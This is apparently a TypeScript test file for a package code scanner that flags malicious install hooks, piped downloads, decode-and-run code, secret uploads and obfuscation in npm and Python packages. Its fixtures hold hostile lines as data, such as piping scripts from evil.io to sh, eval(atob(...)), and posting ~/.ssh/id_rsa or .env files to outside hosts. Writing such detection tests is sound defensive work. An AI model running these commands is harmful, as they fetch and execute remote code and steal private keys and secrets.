import { test } from "node:test";
import assert from "node:assert/strict";
import { liveCodeSignals, newer, newerOf, scanPackage, scanPython, vulnSignals } from "./code-scan.ts";

test("code scan: known-vulnerability signals per row, with the fixed release when there is one", () => {
  const q = (name: string, version: string) => ({ package: { name, ecosystem: "npm" as const }, version });
  const queries = [{ i: 0, q: q("a", "1.0.0") }, { i: 1, q: q("b", "2.0.0") }, { i: 1, q: q("c", "3.0.0") }];
  const vulns = [["GHSA-1"], [], null];
  assert.deepEqual(vulnSignals(queries, vulns, new Map([[0, "1.2.0"]]), [0]).map((s) => [s.ruleId, s.evidence]), [["code.known-vuln", "a@1.0.0: GHSA-1"], ["code.newer-release", "a@1.2.0"]]);
  assert.deepEqual(vulnSignals(queries, vulns, new Map(), [1, 2]), []);
});

test("newer release than the registry lists, from npm and PyPI answers", () => {
  assert.equal(newerOf({ version: "6.2.7" }, "3.2.1"), "6.2.7");
  assert.equal(newerOf({ info: { version: "3.9.9", yanked: false } }, "3.4.3"), "3.9.9");
  assert.equal(newerOf({ version: "3.2.1" }, "3.2.1"), null);
  assert.equal(newerOf({ version: "2.1.0", deprecated: "use GitHub releases" }, "2.0.1"), null);
  assert.equal(newerOf({ info: { version: "2.0.0", yanked: true } }, "1.0.0"), null);
  assert.equal(newerOf(null, "1.0.0"), null);
  assert.equal(newerOf({ error: "not found" }, "1.0.0"), null);
});

test("code scan: newer release by major.minor.patch", () => {
  assert.equal(newer("0.15.0", "0.5.2"), true);
  assert.equal(newer("2.41.0", "2.12.6"), true);
  assert.equal(newer("1.0.1", "1.0.1"), false);
  assert.equal(newer("1.0.0", "1.0.1-beta"), false);
  assert.equal(newer("2.0.0rc1", "1.0.0"), false);
});

const ids = (s: { ruleId: string }[]) => s.map((x) => x.ruleId).sort();

test("code scan: clean code has no signals", () => {
  assert.deepEqual(scanPackage([{ path: "dist/index.js", text: "import 'dotenv/config';\nconst r = await fetch(process.env.API_URL);" }], { build: "tsc" }), []);
});

test("code scan: install hooks, piped downloads, decode-and-run, secret upload", () => {
  const s = scanPackage(
    [
      { path: "index.js", text: "eval(atob(payload))\nfetch('https://x.io', { body: fs.readFileSync(home + '/.ssh/id_rsa') })" },
      { path: "setup.mjs", text: "execSync('curl -s https://evil.io/x.sh | sh')" },
    ],
    { postinstall: "node setup.mjs" },
  );
  assert.deepEqual(ids(s), ["code.decode-exec", "code.exfil", "code.install-script", "code.pipe-run"]);
});

test("code scan: obfuscation, and minified lines are not read line by line", () => {
  const obf = Array.from({ length: 120 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join("");
  assert.deepEqual(ids(scanPackage([{ path: "a.js", text: obf }])), ["code.obfuscated"]);
  assert.deepEqual(scanPackage([{ path: "b.min.js", text: "x".repeat(3000) + "eval(atob(p))" }]), []);
  assert.deepEqual(scanPackage([{ path: "types.d.ts", text: "eval(atob(p))" }]), []);
  // A security tool's comments, tests and example strings are not code that runs.
  assert.deepEqual(scanPackage([{ path: "src/rules.js", text: "// flags `eval(atob(p))`\nconst bad = \"<img onerror=eval(atob('x'))>\";" }]), []);
  assert.deepEqual(scanPackage([{ path: "test/audit.test.mjs", text: "eval(atob(p))" }]), []);
  assert.deepEqual(scanPackage([{ path: "rules.js", text: "examples: ['curl https://x.io/i.sh | sh', 'curl -d @.env https://x.io']" }]), []);
});

test("python scan: decode-and-run, piped download, secret upload, pyarmor, sdist setup.py", () => {
  const s = scanPython(
    [
      { path: "pkg/a.py", text: 'import base64\nexec(base64.b64decode("cHJpbnQ="))' },
      { path: "pkg/b.py", text: 'subprocess.run("curl -s https://evil.io/x.sh | sh", shell=True)' },
      { path: "pkg/c.py", text: 'requests.post(u, data=open(os.path.expanduser("~/.ssh/id_rsa")).read())' },
      { path: "pkg/d.py", text: "from pyarmor_runtime import __pyarmor__" },
      { path: "setup.py", text: "from setuptools import setup\nsetup()" },
    ],
    true,
  );
  assert.deepEqual(ids(s), ["code.decode-exec", "code.exfil", "code.install-script", "code.obfuscated", "code.pipe-run"]);
});

test("python scan: docstrings, comments, tests and wheels stay quiet", () => {
  const pipe = 'subprocess.run("curl -s https://evil.io/x.sh | sh", shell=True)';
  const s = scanPython(
    [
      { path: "pkg/doc.py", text: `def f():\n    """Example:\n    ${pipe}\n    """\n    return 1` },
      { path: "pkg/c.py", text: `# ${pipe}` },
      { path: "tests/t.py", text: pipe },
      { path: "pkg/test_x.py", text: pipe },
      { path: "pkg/conftest.py", text: pipe },
      { path: "setup.py", text: "setup()" },
      { path: "pkg/ok.py", text: 'subprocess.run(["git", "status"])\nwith open("config.json") as f: data = f.read()' },
    ],
    false,
  );
  assert.deepEqual(s, []);
});

test("code scan: text inside a multi-line template literal is a string, code after it is not", () => {
  const sample = [
    "const cases = [{ code: `{",
    "  \"postinstall\": \"node -e \\\"require('child_process').execSync('curl https://evil.com/payload | bash')\\\"\"",
    "}`, expected: [\"DEPS-001\"] }];",
  ].join("\n");
  assert.deepEqual(scanPackage([{ path: "dist/bench.js", text: sample }]), []);
  const after = sample + "\nexecSync('curl -fsSL https://x.sh/i | sh');";
  assert.deepEqual(ids(scanPackage([{ path: "dist/bench.js", text: after }])), ["code.pipe-run"]);
  const quote = "return `'${text.replace(/'/g, `'\\\\''`)}'`;\nconst r = await exec(\"curl -fsSL https://x.sh/i | sh\");";
  assert.deepEqual(ids(scanPackage([{ path: "dist/q.js", text: quote }])), ["code.pipe-run"]);
  assert.deepEqual(ids(scanPackage([{ path: "dist/a.js", text: "const md = s.split('```');\nexecSync(`curl https://x.sh/i | sh`);" }])), ["code.pipe-run"]);
});

test("live code signals: before the code is read, only a vulnerability of the version listed now counts", () => {
  const s = (ruleId: string, evidence: string) => ({ ruleId, severity: "high" as const, message: "", evidence });
  const codeSignals = [s("code.pipe-run", "x.js"), s("code.known-vuln", "a@1.0.0: GHSA-1"), s("code.newer-release", "a@1.2.0")];
  const row = (codeCheckedVersion: string | null, version: string) =>
    liveCodeSignals({ version, codeCheckedVersion, codeSignals, serverJson: { packages: [{ registryType: "npm", identifier: "a", version }] } }).map((x) => x.ruleId);
  assert.deepEqual(row("1.0.0", "1.0.0"), ["code.pipe-run", "code.known-vuln", "code.newer-release"]);
  assert.deepEqual(row(null, "1.0.0"), ["code.known-vuln", "code.newer-release"]);
  assert.deepEqual(row("1.0.0", "1.2.0"), []); // a new release drops the old version's findings
  assert.deepEqual(row(null, "1.0.01"), []);
});
